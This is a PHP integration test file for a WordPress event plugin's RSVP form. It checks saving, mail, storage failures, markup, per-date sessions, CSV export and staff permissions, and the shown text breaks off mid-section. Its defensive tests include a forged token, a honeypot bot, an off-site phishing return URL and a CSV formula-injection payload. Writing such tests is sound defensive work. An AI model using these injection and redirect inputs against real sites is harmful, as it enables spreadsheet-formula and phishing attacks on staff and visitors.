<?php
/**
 * The public registration component end to end in-process (F03, F04, F05,
 * F06, F07): submission outcomes, mail and the creation hook only after a
 * confirmed save, the one-time outcome token, neutral duplicate wording,
 * injected storage failures, rendered states and markup, confirmation email
 * dates, the CSV export and the staff cancel permission. ACF absent; events
 * written with FieldStore. Mail never leaves: pre_wp_mail counts it.
 *
 * The real HTTP round trip (logged-out, JavaScript disabled, plain POST and
 * redirect) needs a running site and a browser, so it is not part of this file.
 *
 *   SKM_IT_DB=skm_it_x wp eval-file wp-content/plugins/skm-events/tests/rsvp-form-test.php
 */

require __DIR__ . '/rsvp-fixtures.php';

use SkmEvents\Fields\FieldStore;
use SkmEvents\Rsvp\RsvpAdmin;
use SkmEvents\Rsvp\RsvpEligibility;
use SkmEvents\Rsvp\RsvpForm;
use SkmEvents\Rsvp\RsvpMailer;
use SkmEvents\Rsvp\RsvpRepository as R;
use SkmEvents\Rsvp\RsvpTable;
use SkmTest\RsvpFixtures;

$t    = new SkmTest\Checks();
$fx   = new RsvpFixtures();
$form = new RsvpForm();
$repo = new R();
global $wpdb;
$table = RsvpTable::table_name();
$chi   = new DateTimeZone( 'America/Chicago' );

/** Render the component as the visitor sees it after a submission's redirect. */
$after = static function ( array $outcome, int $event_id ) use ( $form ): string {
	$url = $form->redirect_url( $outcome );
	parse_str( (string) parse_url( $url, PHP_URL_QUERY ), $q );
	$_GET = $q;
	$html = $form->render( $event_id );
	$_GET = [];
	return $html;
};
$notice = static function ( string $html ): string {
	return preg_match( '/<div class="skm-rsvp-notice[^>]*>(.*?)<\/div>/s', $html, $m ) ? trim( wp_strip_all_tags( $m[1] ) ) : '';
};

try {
	// ------------------------------------------------------------ outcomes
	$t->section( 'Saved, duplicate, mail and the creation hook (F04)' );
	$ev = $fx->event( [ 'rsvp_capacity' => 5, 'rsvp_fields' => [ [ 'label' => 'Affiliation', 'type' => 'text', 'choices' => '', 'required' => true ], [ 'label' => 'Meal', 'type' => 'select', 'choices' => "Fish\nVeg", 'required' => false ] ] ], 'publish', 'Gala Night' );
	$fx->reset_counts();
	$o = $form->submit( RsvpFixtures::post_data( $ev, 'ada@example.com', [ 'skm_rsvp_f_affiliation' => 'Engine', 'skm_rsvp_f_meal' => 'Veg' ] ) );
	$row = $repo->find( $ev, '', 'ada@example.com' );
	$t->check( 'saved: row stored with answers', $o['code'] === R::SAVED && $row && json_decode( $row->fields, true ) === [ 'affiliation' => 'Engine', 'meal' => 'Veg' ] );
	$t->check( 'saved: one mail, one hook, mail_status "sent"', $fx->mails === 1 && $fx->created === 1 && $row->mail_status === R::MAIL_SENT );
	$saved_html = $after( $o, $ev );

	$fx->reset_counts();
	$d = $form->submit( RsvpFixtures::post_data( $ev, 'ADA@example.com', [ 'skm_rsvp_f_affiliation' => 'Other' ] ) );
	$t->check( 'duplicate: no mail, no hook, nothing written', $d['code'] === R::DUPLICATE && $fx->mails === 0 && $fx->created === 0 && count( $fx->rows( $ev ) ) === 1 );
	$dup_html = $after( $d, $ev );
	$t->check( 'duplicate and saved show the SAME neutral text', $notice( $saved_html ) !== '' && $notice( $saved_html ) === $notice( $dup_html ) );
	$t->check( 'neutral text names the event and promises no email', strpos( $notice( $saved_html ), 'Gala Night' ) !== false && stripos( $notice( $saved_html ), 'email' ) === false );
	$t->check( 'success notice: role=status, focusable, autofocus', (bool) preg_match( '/class="skm-rsvp-notice is-success" role="status" tabindex="-1" autofocus/', $saved_html ) );
	$t->check( 'whole-event success hides the form', strpos( $saved_html, '<form' ) === false );

	$t->section( 'Mail off / mail failing: the registration stays saved (F04)' );
	$fx->update( $ev, [ 'rsvp_send_confirmation' => false ] );
	$fx->reset_counts();
	$o = $form->submit( RsvpFixtures::post_data( $ev, 'nomail@example.com', [ 'skm_rsvp_f_affiliation' => 'X' ] ) );
	$t->check( 'confirmation off: saved, zero mail, mail_status "disabled", hook fired', $o['code'] === R::SAVED && $fx->mails === 0 && $fx->created === 1 && $repo->find( $ev, '', 'nomail@example.com' )->mail_status === R::MAIL_DISABLED );
	$fx->update( $ev, [ 'rsvp_send_confirmation' => true ] );
	$fx->mail_result = false;
	$fx->reset_counts();
	$o   = $form->submit( RsvpFixtures::post_data( $ev, 'mailfail@example.com', [ 'skm_rsvp_f_affiliation' => 'X' ] ) );
	$row = $repo->find( $ev, '', 'mailfail@example.com' );
	$t->check( 'mail failure: row stays confirmed, mail_status "failed"', $o['code'] === R::SAVED && $row->status === R::STATUS_CONFIRMED && $row->mail_status === R::MAIL_FAILED && $fx->mails === 1 );
	$t->check( 'mail failure: visitor sees the accurate neutral text', $notice( $after( $o, $ev ) ) === $notice( $saved_html ) );
	$fx->mail_result = true;
	$admin = new RsvpAdmin( $repo );
	$csv   = $admin->csv_rows( $ev );
	$col   = array_search( 'email_sent', $csv[0], true );
	$t->check( 'staff see the mail status (CSV column)', in_array( 'failed', array_column( $csv, $col ), true ) && in_array( 'disabled', array_column( $csv, $col ), true ) && in_array( 'sent', array_column( $csv, $col ), true ) );

	$t->section( 'Injected storage failures: no success, no hook, no mail (F04)' );
	$lim   = $fx->event( [ 'rsvp_capacity' => 3 ] );
	$unlim = $fx->event( [ 'rsvp_capacity' => 0 ] );
	$injections = [
		'INSERT fails'        => '/^\s*INSERT INTO ' . preg_quote( $table, '/' ) . '/i',
		'duplicate read fails' => '/^SELECT \* FROM ' . preg_quote( $table, '/' ) . ' WHERE event_id/i',
	];
	foreach ( [ 'limited' => $lim, 'unlimited' => $unlim ] as $label => $id ) {
		foreach ( $injections as $what => $pattern ) {
			$fx->reset_counts();
			$f = $fx->break_queries( $pattern );
			$o = $form->submit( RsvpFixtures::post_data( $id, 'fail@example.com' ) );
			$fx->unfilter( 'query', $f );
			$html = $after( $o, $id );
			$t->check( "$label, $what: storage_error, no row, no hook, no mail", $o['code'] === R::STORAGE_ERROR && $fx->rows( $id ) === [] && $fx->created === 0 && $fx->mails === 0 );
			$t->check( "$label, $what: visitor told it was not saved (role=alert)", strpos( $notice( $html ), 'could not be saved' ) !== false && strpos( $html, 'role="alert"' ) !== false );
		}
		$fx->reset_counts();
		$wpdb->query( "RENAME TABLE {$table} TO {$table}_away" );
		$o = $form->submit( RsvpFixtures::post_data( $id, 'fail@example.com' ) );
		$wpdb->query( "RENAME TABLE {$table}_away TO {$table}" );
		$t->check( "$label, table missing: storage_error, no hook, no mail", $o['code'] === R::STORAGE_ERROR && $fx->created === 0 && $fx->mails === 0 && $fx->rows( $id ) === [] );
	}

	$t->section( 'Forged / stale / bogus submissions (F04, F05)' );
	$_GET = [ 'skm_rsvp_result' => 'ok' ];
	$t->check( 'the 1.8 result query arg shows nothing', $notice( $form->render( $lim ) ) === '' );
	$_GET = [ 'skm_rsvp' => str_repeat( 'a', 32 ) ];
	$t->check( 'a forged token shows nothing', $notice( $form->render( $lim ) ) === '' );
	$_GET = [];
	$url = $form->redirect_url( [ 'code' => R::SAVED, 'event' => $lim, 'date' => '', 'reason' => '', 'fields' => [], 'id' => 0 ] );
	$t->check( 'the redirect carries only a token (no outcome)', strpos( $url, 'saved' ) === false && (bool) preg_match( '/[?&]skm_rsvp=[A-Za-z0-9]{32}$/', $url ) );
	parse_str( (string) parse_url( $url, PHP_URL_QUERY ), $q );
	$_GET = $q;
	$form->render( $lim );
	$_GET = [];
	$t->check( 'the token is single-use (deleted on first read)', get_transient( 'skm_rsvp_o_' . $q['skm_rsvp'] ) === false );
	$t->check( 'off-site return URL ignored (back to the event)', strpos( $form->redirect_url( [ 'code' => R::FULL, 'event' => $lim, 'date' => '', 'reason' => '', 'fields' => [], 'id' => 0 ], 'https://evil.example/phish' ), (string) get_permalink( $lim ) ) === 0 );

	$fx->reset_counts();
	$o = $form->submit( RsvpFixtures::post_data( $lim, 'stale@example.com', [ '_skm_rsvp_nonce' => 'deadbeef00' ] ) );
	$t->check( 'stale nonce: invalid, nothing saved', $o['code'] === R::INVALID && $o['reason'] === 'expired' && $fx->rows( $lim ) === [] );
	$t->check( 'stale nonce: clear "submit again" message, never success', strpos( $notice( $after( $o, $lim ) ), 'expired' ) !== false );
	$o = $form->submit( RsvpFixtures::post_data( $lim, 'bot@example.com', [ 'skm_rsvp_website' => 'http://spam' ] ) );
	$t->check( 'honeypot: invalid, nothing saved, no success shown', $o['code'] === R::INVALID && $fx->rows( $lim ) === [] && strpos( $after( $o, $lim ), 'is-success' ) === false );
	$o = $form->submit( RsvpFixtures::post_data( $ev, 'q@example.com', [ 'skm_rsvp_f_meal' => 'Steak' ] ) );
	$msg = $notice( $after( $o, $ev ) );
	$t->check( 'missing required answer: invalid, names the field', $o['code'] === R::INVALID && $o['fields'] === [ 'f_affiliation' ] && strpos( $msg, 'Affiliation' ) !== false );
	$o = $form->submit( RsvpFixtures::post_data( $ev, 'q@example.com', [ 'skm_rsvp_name' => '', 'skm_rsvp_email' => 'nope', 'skm_rsvp_f_affiliation' => 'A' ] ) );
	$t->check( 'missing name / bad email: invalid with both fields marked', $o['fields'] === [ 'name', 'email' ] && substr_count( $after( $o, $ev ), 'aria-invalid="true"' ) === 2 );
	$o = $form->submit( RsvpFixtures::post_data( $ev, 'forged@example.com', [ 'skm_rsvp_f_affiliation' => 'A', 'skm_rsvp_f_meal' => 'Steak' ] ) );
	$t->check( 'a posted select value that is not a choice is not stored', $o['code'] === R::SAVED && json_decode( $repo->find( $ev, '', 'forged@example.com' )->fields, true )['meal'] === '' );
	$o = $form->submit( RsvpFixtures::post_data( $lim, 'array@example.com', [ 'skm_rsvp_name' => [ 'x' ] ] ) );
	$t->check( 'array-shaped input is rejected, not fatal', $o['code'] === R::INVALID );

	$targets = [
		'draft'     => $fx->event( [], 'draft' ),
		'private'   => $fx->event( [], 'private' ),
		'canceled'  => $fx->event( [ 'event_status' => 'canceled' ] ),
		'postponed' => $fx->event( [ 'event_status' => 'postponed' ] ),
		'non-event' => $fx->post( 'post', [ 'rsvp_enabled' => '1' ] ),
		'missing'   => 999999991,
	];
	$trash = $fx->event();
	wp_trash_post( $trash );
	$targets['trashed'] = $trash;
	foreach ( $targets as $label => $id ) {
		$fx->reset_counts();
		$o = $form->submit( RsvpFixtures::post_data( $id, 'direct@example.com' ) );
		$t->check( "direct POST to $label: closed, nothing saved, no mail", $o['code'] === R::CLOSED && $fx->rows( $id ) === [] && $fx->mails === 0 && $fx->created === 0 );
	}

	// ------------------------------------------------------------ render
	$t->section( 'Rendered states and markup (F03)' );
	foreach ( [ 'draft' => $targets['draft'], 'non-event' => $targets['non-event'], 'missing' => 999999991, 'trashed' => $trash, 'rsvp off' => $fx->event( [ 'rsvp_enabled' => false ] ) ] as $label => $id ) {
		$t->check( "$label: renders nothing", $form->render( $id ) === '' );
	}
	$open = $fx->event( [ 'rsvp_capacity' => 10 ] );
	$repo->register( $open, '', 'One', 'one@example.com' );
	$html = $form->render( $open );
	$t->check( 'open: a POST form to the event, with nonce, event id and return URL', (bool) preg_match( '/<form class="skm-rsvp-form" method="post" action="' . preg_quote( esc_url( get_permalink( $open ) ), '/' ) . '">/', $html )
		&& strpos( $html, 'name="_skm_rsvp_nonce"' ) !== false && strpos( $html, 'name="skm_rsvp_event" value="' . $open . '"' ) !== false && strpos( $html, 'name="skm_rsvp_return"' ) !== false );
	$t->check( 'open: labelled name/email, required + aria-required, autocomplete',
		strpos( $html, '<label for="skm-rsvp-' . $open . '-name">' ) !== false && strpos( $html, '<label for="skm-rsvp-' . $open . '-email">' ) !== false
		&& substr_count( $html, 'required aria-required="true"' ) === 2 && strpos( $html, 'autocomplete="name"' ) !== false && strpos( $html, 'autocomplete="email"' ) !== false );
	$t->check( 'open: a labelled section with a heading', strpos( $html, '<section class="skm-rsvp" id="skm-rsvp-' . $open . '" aria-labelledby="skm-rsvp-' . $open . '-title">' ) === 0 );
	$t->check( 'open, 9 of 10 left: "only a few places left", never the count', strpos( $html, 'Only a few places left.' ) !== false && strpos( $html, '9 places' ) === false );
	$t->check( 'open: honeypot hidden from people and assistive tech', (bool) preg_match( '/class="skm-rsvp-hp" aria-hidden="true"/', $html ) );

	$full = $fx->event( [ 'rsvp_capacity' => 1, 'rsvp_full_message' => 'Sold out — join the waitlist by phone.' ] );
	$repo->register( $full, '', 'Only', 'only@example.com' );
	$html = $form->render( $full );
	$t->check( 'full: custom message, no form', strpos( $html, 'Sold out — join the waitlist by phone.' ) !== false && strpos( $html, '<form' ) === false && strpos( $html, 'is-full' ) !== false );
	$html = $form->render( $targets['canceled'] );
	$t->check( 'canceled: says so, no form', strpos( $html, 'has been canceled' ) !== false && strpos( $html, '<form' ) === false );
	$t->check( 'postponed: says so, no form', strpos( $form->render( $targets['postponed'] ), 'has been postponed' ) !== false );
	$past = $fx->event( [ 'start_at' => RsvpFixtures::at( '-1 days', '18:00:00' ) ] );
	$t->check( 'closed (start passed): says closed, no form', strpos( $form->render( $past ), 'Registration for this event is closed.' ) !== false && strpos( $form->render( $past ), '<form' ) === false );
	$opens_at = RsvpFixtures::at( '+3 days', '09:00:00' );
	$soon     = $fx->event( [ 'rsvp_opens_at' => $opens_at ] );
	$html     = $form->render( $soon );
	$opens_dt = new DateTimeImmutable( $opens_at, $chi );
	$t->check( 'not yet open: shows when it opens (event timezone)', strpos( $html, 'Registration opens ' . wp_date( 'l, F j, Y', $opens_dt->getTimestamp(), $chi ) . ', 9:00 am ' . $opens_dt->format( 'T' ) ) !== false && strpos( $html, '<form' ) === false );

	// ------------------------------------------------------------ per date
	$t->section( 'Per-date registration through the form (F06)' );
	$first  = RsvpFixtures::at( '+7 days', '18:00:00' );
	$weekly = $fx->event( [
		'start_at'               => $first,
		'end_at'                 => RsvpFixtures::at( '+7 days', '19:30:00' ),
		'recurrence_enabled'     => true,
		'recurrence_frequency'   => 'weekly',
		'recurrence_interval'    => 1,
		'recurrence_weekly_days' => [ strtolower( ( new DateTimeImmutable( $first, $chi ) )->format( 'D' ) ) ],
		'recurrence_end_mode'    => 'after_count',
		'recurrence_count'       => 3,
		'rsvp_scope'             => 'occurrence',
		'rsvp_capacity'          => 1,
	], 'publish', 'Weekly Class' );
	$sessions = ( new RsvpEligibility() )->event( $weekly )['sessions'];
	[ $s1, $s2, $s3 ] = $sessions;
	$html = $form->render( $weekly );
	$t->check( 'a fieldset with a legend and one radio per open date', strpos( $html, '<fieldset class="skm-rsvp-sessions">' ) !== false && strpos( $html, '<legend>Choose a date' ) !== false && substr_count( $html, 'type="radio"' ) === 3 );
	$_GET = [ 'skm_occ' => $s2['date'] ];
	$t->check( '?skm_occ preselects that date', (bool) preg_match( '/value="' . $s2['date'] . '" required checked/', $form->render( $weekly ) ) );
	$_GET = [ 'skm_occ' => '1999-01-01' ];
	$t->check( 'an unknown ?skm_occ preselects nothing', strpos( $form->render( $weekly ), 'checked' ) === false );
	$_GET = [];

	$fx->reset_counts();
	$o = $form->submit( RsvpFixtures::post_data( $weekly, 'ada@example.com', [ 'skm_rsvp_date' => $s2['date'] ] ) );
	$t->check( 'registered for the chosen date', $o['code'] === R::SAVED && $repo->find( $weekly, $s2['key'], 'ada@example.com' ) !== null );
	$html = $after( $o, $weekly );
	$when = RsvpMailer::when( $s2['occurrence']->start, $s2['occurrence']->end, false );
	$t->check( 'the chosen date is visible after the redirect', strpos( $notice( $html ), 'Weekly Class on ' . $when ) !== false );
	$t->check( 'the form now shows that date as full (disabled)', (bool) preg_match( '/value="' . $s2['date'] . '" required disabled/', $html ) && strpos( $html, '(full)' ) !== false );
	$t->check( 'the redirect keeps the date (?skm_occ)', strpos( $form->redirect_url( $o ), 'skm_occ=' . $s2['date'] ) !== false );
	$t->check( 'confirmation mail states the chosen date', $fx->mails === 1 && strpos( $fx->mail_log[0][2], 'When: ' . $when ) !== false );
	$o = $form->submit( RsvpFixtures::post_data( $weekly, 'ada@example.com', [ 'skm_rsvp_date' => $s3['date'] ] ) );
	$t->check( 'the same person registers for a second date', $o['code'] === R::SAVED );
	$o = $form->submit( RsvpFixtures::post_data( $weekly, 'bob@example.com', [ 'skm_rsvp_date' => $s2['date'] ] ) );
	$bob_full = $notice( $after( $o, $weekly ) );
	$t->check( 'a full date: "that date is now full"', $o['code'] === R::FULL && strpos( $bob_full, 'that date is now full' ) !== false );
	$fx->reset_counts();
	$o = $form->submit( RsvpFixtures::post_data( $weekly, 'ada@example.com', [ 'skm_rsvp_date' => $s2['date'] ] ) );
	$t->check( 'a full date answers a REGISTERED address exactly as a stranger (no attendance oracle), no mail, no hook', $o['code'] === R::FULL && $notice( $after( $o, $weekly ) ) === $bob_full && $fx->mails === 0 && $fx->created === 0, $bob_full );
	$o = $form->submit( RsvpFixtures::post_data( $weekly, 'bob@example.com', [ 'skm_rsvp_date' => '2001-01-01' ] ) );
	$t->check( 'a posted date that is not offered: invalid, asks to choose', $o['code'] === R::INVALID && strpos( $notice( $after( $o, $weekly ) ), 'choose one of the dates' ) !== false );
	$o = $form->submit( RsvpFixtures::post_data( $weekly, 'bob@example.com' ) );
	$t->check( 'no date posted: invalid', $o['code'] === R::INVALID && $o['reason'] === 'session' );

	$repo->import_historical( $weekly, 'Legacy Lou', 'lou@example.com', [ 'source' => 'tec-import' ] );
	$csv  = ( new RsvpAdmin( $repo ) )->csv_rows( $weekly );
	$byEm = [];
	foreach ( array_slice( $csv, 1 ) as $line ) {
		$byEm[ $line[1] ][] = $line[2];
	}
	$t->check( 'CSV dates match the chosen sessions', in_array( $when, $byEm['ada@example.com'], true ) && in_array( RsvpMailer::when( $s3['occurrence']->start, $s3['occurrence']->end, false ), $byEm['ada@example.com'], true ) );
	$t->check( 'CSV labels legacy rows "Whole event"', $byEm['lou@example.com'] === [ 'Whole event' ] );
	$t->check( 'CSV filtered to one date', count( ( new RsvpAdmin( $repo ) )->csv_rows( $weekly, $s2['date'] ) ) === 2 );

	// ------------------------------------------------------------ mailer dates
	$t->section( 'Confirmation email dates (F06.5)' );
	$m    = new RsvpMailer();
	$d30  = new DateTimeImmutable( RsvpFixtures::at( '+30 days', '18:00:00' ), $chi );
	$day  = static fn( DateTimeImmutable $d ) => wp_date( 'l, F j, Y', $d->getTimestamp(), $chi );
	$one  = $fx->event( [ 'start_at' => $d30->format( 'Y-m-d H:i:s' ), 'end_at' => $d30->modify( '+2 hours' )->format( 'Y-m-d H:i:s' ) ] );
	$t->check( 'one-off: date, time range and zone abbreviation', $m->when_lines( $one, '' ) === [ 'When: ' . $day( $d30 ) . ', 6:00 pm – 8:00 pm ' . $d30->format( 'T' ) ] );
	$allday = $fx->event( [ 'start_at' => $d30->format( 'Y-m-d 00:00:00' ), 'end_at' => $d30->format( 'Y-m-d 00:00:00' ), 'all_day' => true ] );
	$t->check( 'all-day: "(all day)", no time', $m->when_lines( $allday, '' ) === [ 'When: ' . $day( $d30 ) . ' (all day)' ] );
	$multi = $fx->event( [ 'start_at' => $d30->format( 'Y-m-d 00:00:00' ), 'end_at' => $d30->modify( '+2 days' )->format( 'Y-m-d 00:00:00' ), 'all_day' => true ] );
	$t->check( 'multi-day all-day: first – last day', $m->when_lines( $multi, '' ) === [ 'When: ' . $day( $d30 ) . ' – ' . $day( $d30->modify( '+2 days' ) ) . ' (all day)' ] );
	$late = $fx->event( [ 'start_at' => $d30->format( 'Y-m-d 22:00:00' ), 'end_at' => $d30->modify( '+1 day' )->format( 'Y-m-d 02:00:00' ) ] );
	$e2   = $d30->modify( '+1 day' );
	$t->check( 'overnight: both days with their times', $m->when_lines( $late, '' ) === [ 'When: ' . $day( $d30 ) . ', 10:00 pm ' . $d30->format( 'T' ) . ' – ' . $day( $e2 ) . ', 2:00 am ' . $e2->format( 'T' ) ] );
	// Weekly on TOMORROW's weekday in the event's timezone, so the next date
	// is tomorrow 6 pm whatever the time of day. (On today's weekday the
	// expected date flipped to next week once today's 6 pm had passed.)
	$sfirst = RsvpFixtures::at( '-13 days', '18:00:00' );
	$series = $fx->event( [
		'start_at'               => $sfirst,
		'end_at'                 => RsvpFixtures::at( '-13 days', '19:00:00' ),
		'recurrence_enabled'     => true,
		'recurrence_frequency'   => 'weekly',
		'recurrence_interval'    => 1,
		'recurrence_weekly_days' => [ strtolower( ( new DateTimeImmutable( $sfirst, $chi ) )->format( 'D' ) ) ],
		'rsvp_closes_at'         => RsvpFixtures::at( '+60 days', '00:00:00' ),
	] );
	$lines = $m->when_lines( $series, '' );
	$snext = new DateTimeImmutable( RsvpFixtures::at( '+1 days', '18:00:00' ), $chi );
	$t->check( 'whole-event series: the NEXT date, not the first, and says it repeats',
		( $lines[0] ?? '' ) === 'When: ' . RsvpMailer::when( $snext, $snext->modify( '+1 hour' ), false ) && strpos( $lines[1] ?? '', 'repeats' ) !== false, implode( ' / ', $lines ) );
	$fx->reset_counts();
	$o = $form->submit( RsvpFixtures::post_data( $series, 'series@example.com' ) );
	$t->check( 'and that is what the sent email says', $o['code'] === R::SAVED && strpos( $fx->mail_log[0][2], $lines[0] ) !== false && strpos( $fx->mail_log[0][2], 'repeats' ) !== false );
	$t->check( 'confirmation filter still applies', ( function () use ( $form, $fx, $one ) {
		$f = static fn( $mail ) => [ 'subject' => 'Filtered', 'body' => $mail['body'], 'headers' => [] ];
		add_filter( 'skm_events_rsvp_confirmation', $f );
		$fx->reset_counts();
		$form->submit( RsvpFixtures::post_data( $one, 'filtered@example.com' ) );
		remove_filter( 'skm_events_rsvp_confirmation', $f );
		return ( $fx->mail_log[0][1] ?? '' ) === 'Filtered';
	} )() );

	// ------------------------------------------------------------ staff cancel
	$t->section( 'Staff cancellation permission (F07)' );
	$cev   = $fx->event( [ 'rsvp_capacity' => 1 ] );
	$r1    = $repo->register( $cev, '', 'Seat Holder', 'holder@example.com' );
	$users = [];
	foreach ( [ 'editor', 'author', 'subscriber' ] as $role ) {
		$users[ $role ] = (int) wp_insert_user( [ 'user_login' => 'rsvp_' . $role . '_' . wp_generate_password( 6, false ), 'user_pass' => wp_generate_password(), 'role' => $role ] );
	}
	$admin = new RsvpAdmin( $repo );
	foreach ( [ 'author', 'subscriber' ] as $role ) {
		wp_set_current_user( $users[ $role ] );
		$t->check( "$role cannot cancel", $admin->cancel_rsvp( (int) $r1['id'] ) === 'forbidden' && $repo->get( (int) $r1['id'] )->status === R::STATUS_CONFIRMED );
	}
	wp_set_current_user( $users['editor'] );
	$t->check( 'editor cancels; the seat is free', $admin->cancel_rsvp( (int) $r1['id'] ) === 'canceled' && $repo->count_confirmed( $cev ) === 0 );
	$t->check( 'repeat cancel: "already", nothing changes', $admin->cancel_rsvp( (int) $r1['id'] ) === 'already' );
	$t->check( 'unknown row: "not_found"', $admin->cancel_rsvp( 999999999 ) === 'not_found' );
	wp_set_current_user( 0 );
	$t->check( 'visitor re-registers into the freed seat (same row restored)', $form->submit( RsvpFixtures::post_data( $cev, 'holder@example.com' ) )['id'] === (int) $r1['id'] && $repo->count_confirmed( $cev ) === 1 );
	require_once ABSPATH . 'wp-admin/includes/user.php';
	foreach ( $users as $uid ) {
		wp_delete_user( $uid );
	}

	// ------------------------------------------------------------ review fixes
	$t->section( 'A full event never reveals who is registered (F04)' );
	$fev = $fx->event( [ 'rsvp_capacity' => 1 ], 'publish', 'Small Room' );
	$form->submit( RsvpFixtures::post_data( $fev, 'holder@example.com' ) );
	$fx->reset_counts();
	$reg   = $form->submit( RsvpFixtures::post_data( $fev, 'holder@example.com' ) );
	$str   = $form->submit( RsvpFixtures::post_data( $fev, 'stranger@example.com' ) );
	$n_reg = $notice( $after( $reg, $fev ) );
	$t->check( 'registered and unregistered address: same outcome and same text on a full event', $reg['code'] === R::FULL && $str['code'] === R::FULL && $n_reg === $notice( $after( $str, $fev ) ), $n_reg );
	$t->check( 'the full text is true for both (place unaffected); nothing written, mailed or announced', strpos( $n_reg, 'your place is unaffected' ) !== false && count( $fx->rows( $fev ) ) === 1 && $fx->mails === 0 && $fx->created === 0 );
	$f   = $fx->break_queries( '/^SELECT COUNT\(\*\) FROM ' . preg_quote( $table, '/' ) . '/i' );
	$cnt = $repo->register( $fev, '', 'Holder', 'holder@example.com' );
	$fx->unfilter( 'query', $f );
	$t->check( 'registered address, count read fails: storage_error (never "thank you")', $cnt['result'] === R::STORAGE_ERROR );

	$t->section( 'Session labels in the event timezone, on any post status (F06)' );
	$t->check( 'the site timezone differs from the events below', SkmEvents\Support\Helpers::tz()->getName() === 'America/New_York', SkmEvents\Support\Helpers::tz()->getName() );
	$weekly_in = static function ( string $tz, string $time, string $title ) use ( $fx ): int {
		$zone  = new DateTimeZone( $tz );
		$first = RsvpFixtures::at( '+7 days', $time, $tz );
		return $fx->event( [
			'start_at'               => $first,
			'end_at'                 => ( new DateTimeImmutable( $first, $zone ) )->modify( '+1 hour' )->format( 'Y-m-d H:i:s' ),
			'timezone'               => $tz,
			'recurrence_enabled'     => true,
			'recurrence_frequency'   => 'weekly',
			'recurrence_interval'    => 1,
			'recurrence_weekly_days' => [ strtolower( ( new DateTimeImmutable( $first, $zone ) )->format( 'D' ) ) ],
			'recurrence_end_mode'    => 'after_count',
			'recurrence_count'       => 3,
			'rsvp_scope'             => 'occurrence',
		], 'publish', $title );
	};
	$zones = [ 'America/Los_Angeles' => '22:00:00', 'Asia/Tokyo' => '10:00:00', 'America/Chicago' => '23:30:00', 'Pacific/Auckland' => '09:00:00' ];
	$tz_ev = [];
	foreach ( $zones as $tz => $time ) {
		$id   = $weekly_in( $tz, $time, "TZ $tz" );
		$s    = ( new RsvpEligibility() )->event( $id )['sessions'][0];
		$when = RsvpMailer::when( $s['occurrence']->start, $s['occurrence']->end, false );
		$fx->reset_counts();
		$o   = $form->submit( RsvpFixtures::post_data( $id, 'tz@example.com', [ 'skm_rsvp_date' => $s['date'] ] ) );
		$csv = ( new RsvpAdmin( $repo ) )->csv_rows( $id );
		$t->check( "$tz $time: saved; label, CSV, notice and mail all give the session with its time", $o['code'] === R::SAVED
			&& ( new RsvpAdmin( $repo ) )->session_label( $id, $s['key'] ) === $when
			&& ( $csv[1][2] ?? '' ) === $when
			&& strpos( $notice( $after( $o, $id ) ), " on $when" ) !== false
			&& strpos( $fx->mail_log[0][2] ?? '', 'When: ' . $when ) !== false, $when . ' | ' . ( $csv[1][2] ?? '' ) );
		$tz_ev[ $tz ] = [ $id, $s['key'], $when ];
	}
	[ $la, $la_key, $la_when ] = $tz_ev['America/Los_Angeles'];
	foreach ( [ 'draft', 'private' ] as $status ) {
		wp_update_post( [ 'ID' => $la, 'post_status' => $status ] );
		$csv = ( new RsvpAdmin( $repo ) )->csv_rows( $la );
		$t->check( "event switched to $status: staff label and CSV still give the session", ( new RsvpAdmin( $repo ) )->session_label( $la, $la_key ) === $la_when && ( $csv[1][2] ?? '' ) === $la_when );
	}
	$t->check( 'a key whose date is not on the schedule is still "no longer scheduled"', ( new RsvpAdmin( $repo ) )->session_label( $la, $la . ':2001-01-01' ) === 'Session no longer scheduled: 2001-01-01' );

	$t->section( 'Whole-event series with one date left: that date, not the first (F06.5)' );
	$lfirst = RsvpFixtures::at( '-13 days', '18:00:00' );
	$last   = $fx->event( [
		'start_at'               => $lfirst,
		'end_at'                 => RsvpFixtures::at( '-13 days', '19:00:00' ),
		'recurrence_enabled'     => true,
		'recurrence_frequency'   => 'weekly',
		'recurrence_interval'    => 1,
		'recurrence_weekly_days' => [ strtolower( ( new DateTimeImmutable( $lfirst, $chi ) )->format( 'D' ) ) ],
		'recurrence_end_mode'    => 'after_count',
		'recurrence_count'       => 3,
		'rsvp_closes_at'         => RsvpFixtures::at( '+5 days', '00:00:00' ),
	] );
	$d_last = new DateTimeImmutable( RsvpFixtures::at( '+1 days', '18:00:00' ), $chi );
	$expect = 'When: ' . RsvpMailer::when( $d_last, $d_last->modify( '+1 hour' ), false );
	$fx->reset_counts();
	$o = $form->submit( RsvpFixtures::post_data( $last, 'last@example.com' ) );
	$t->check( 'the remaining (future) date, no "repeats" line', ( new RsvpMailer() )->when_lines( $last, '' ) === [ $expect ], implode( ' / ', ( new RsvpMailer() )->when_lines( $last, '' ) ) );
	$t->check( 'and that is what the sent email says', $o['code'] === R::SAVED && strpos( $fx->mail_log[0][2] ?? '', $expect ) !== false );

	$t->section( 'CSV export is RFC 4180 (the formula guard cannot be split)' );
	$cev2    = $fx->event( [ 'rsvp_fields' => [ [ 'label' => 'Affiliation', 'type' => 'text', 'choices' => '', 'required' => false ] ] ] );
	$payload = 'x\\",=2+5,"';
	$o       = $form->submit( RsvpFixtures::post_data( $cev2, 'csv@example.com', [ 'skm_rsvp_name' => 'Back\\"slash', 'skm_rsvp_f_affiliation' => $payload ] ) );
	$h       = fopen( 'php://memory', 'w+' );
	RsvpAdmin::write_csv( $h, ( new RsvpAdmin( $repo ) )->csv_rows( $cev2 ) );
	rewind( $h );
	$parsed = [];
	while ( ( $line = fgetcsv( $h, 0, ',', '"', '' ) ) !== false ) {
		$parsed[] = $line;
	}
	fclose( $h );
	$t->check( 'a backslash-quote answer stays one cell when read as a spreadsheet reads it', $o['code'] === R::SAVED && count( $parsed ) === 2 && count( $parsed[1] ) === count( $parsed[0] ) && end( $parsed[1] ) === $payload && $parsed[1][0] === 'Back\\"slash', wp_json_encode( $parsed[1] ?? [] ) );
	$t->check( 'no cell starts a formula', array_filter( $parsed[1] ?? [], static fn( $c ) => (bool) preg_match( '/^[=+\-@]/', (string) $c ) ) === [] );

	$t->section( 'No storage for outcomes decided before the nonce check' );
	$transients = static function () use ( $wpdb ): int {
		return (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->options} WHERE option_name LIKE '\\_transient\\_skm\\_rsvp\\_o\\_%'" );
	};
	$before = $transients();
	$hp_url = $form->redirect_url( $form->submit( RsvpFixtures::post_data( $lim, 'bot@example.com', [ 'skm_rsvp_website' => 'http://spam' ] ) ) );
